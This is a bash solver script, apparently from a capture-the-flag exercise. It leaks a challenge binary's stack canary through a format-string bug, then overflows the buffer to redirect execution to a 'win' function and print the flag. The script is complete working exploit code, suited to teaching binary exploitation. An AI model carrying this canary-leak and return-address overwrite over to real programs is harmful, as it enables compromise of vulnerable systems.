#!/usr/bin/env bash
# 08 Canary bypass from a Kali terminal: leak the canary with %N$p in the same process (coprocess), overflow keeping it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/08
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
buf=$(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -B5 'call.*fgets' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2)
echo "[*] buffer at rbp-$buf, canary at rbp-0x8 -> $(( buf - 8 )) bytes of padding before the canary"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
echo '%11$p %13$p %15$p %17$p %19$p' >&$OUT
read -t 5 -r line <&$IN; echo "    leak: $line"
canary=$(grep -o '0x[0-9a-f]*00\b' <<<"$line" | awk 'length($0) > 14' | head -1)
echo "[*] canary = $canary (random, lowest byte 00)"
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*($buf-8) + struct.pack('<QQQQ', $canary, 0x4242424242424242, $ret, $win) + b'\n')" >&$OUT
timeout 3 cat <&$IN | tee /tmp/o08 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o08 | head -1)"
